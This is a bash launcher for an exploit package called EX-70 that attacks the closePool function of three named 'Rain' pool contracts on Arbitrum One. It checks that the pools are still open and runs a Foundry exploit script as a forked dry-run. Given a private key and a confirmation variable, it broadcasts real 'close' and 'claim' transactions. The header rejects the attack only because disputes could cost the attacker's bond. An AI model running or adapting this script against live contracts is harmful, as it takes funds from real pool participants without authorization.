#!/usr/bin/env bash
# EX-70 Rain closePool(uint256) invalid winner / early close (Arbitrum One chainId 42161).
# NO-GO: every vulnerable pool has a voting pool owner who can dispute within 2h and take
# the attacker's bond. Package is complete for verification/reproduction only.
# Default: read-only fork dry-run (NO broadcast, NO key). Broadcast guarded by
# CONFIRM_BROADCAST=YES_BROADCAST_EX-70 + PRIVATE_KEY + --broadcast-close|--broadcast-claim.
set -euo pipefail
cd "$(dirname "$0")"

EXPECTED_CHAIN_ID=42161
PIN_BLOCK="${PIN_BLOCK:-535522070}"
MODE="dry-run"
case "${1:-}" in
  ""|--dry-run) MODE="dry-run" ;;
  --broadcast-close|--broadcast-claim) MODE="${1#--}" ;;
  *) echo "usage: $0 [--dry-run|--broadcast-close|--broadcast-claim]"; exit 2 ;;
esac
[[ -n "${RPC_URL:-}" ]] || { if [[ "$MODE" == "dry-run" ]]; then RPC_URL="https://arbitrum.gateway.tenderly.co"; else echo "ABORT: set RPC_URL to an Arbitrum One RPC." >&2; exit 1; fi; }
abort(){ echo "ABORT: $*" >&2; exit 1; }

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "$EXPECTED_CHAIN_ID" ]] || abort "wrong chain id $CHAIN_ID (expected $EXPECTED_CHAIN_ID)"
LIVE=0x0000ee6167936E03B58d80D2F4a3A5B6EEC86f6f
BIGRAIN=0x373294BC2f56e495714C19C4E94e28dD7b89df66
P729B=0x729bF9bcf0ef11dF5C33a3597A58BCDc270bD2C7
for P in "$LIVE" "$BIGRAIN" "$P729B"; do
  FIN="$(cast call "$P" 'poolFinalized()(bool)' --rpc-url "$RPC_URL" | awk '{print $1}')"
  [[ "$FIN" == "false" ]] || abort "$P already finalized"
done
echo "chain=$CHAIN_ID live=$LIVE bigRain=$BIGRAIN 0x729b=$P729B finalized=false ok"

if [[ "$MODE" == "dry-run" ]]; then
  echo "=== EX-70 DRY RUN (simulation only; no tx broadcast) pin=$PIN_BLOCK ==="
  DRY_RUN=true forge script script/Exploit.s.sol:ExploitScript --fork-url "$RPC_URL" --fork-block-number "$PIN_BLOCK" -vv
  echo "=== EX-70 DRY RUN COMPLETE: no transaction signed or broadcast ==="
else
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX-70" ]] || abort "set CONFIRM_BROADCAST=YES_BROADCAST_EX-70 to authorize broadcast"
  [[ -n "${PRIVATE_KEY:-}" ]] || abort "PRIVATE_KEY env required for broadcast (never put it in a file)"
  if [[ "$MODE" == "broadcast-claim" ]]; then
    [[ -n "${EX70_EXECUTOR:-}" ]] || abort "set EX70_EXECUTOR to the address deployed/printed by --broadcast-close"
    STAGE="claim"
  else
    STAGE="close"
  fi
  echo "=== EX-70 BROADCAST stage=$STAGE chain=$CHAIN_ID (NO-GO warning: dispute risk) ==="
  DRY_RUN=false EX70_STAGE="$STAGE" forge script script/Exploit.s.sol:ExploitScript --rpc-url "$RPC_URL" --broadcast -vv
fi
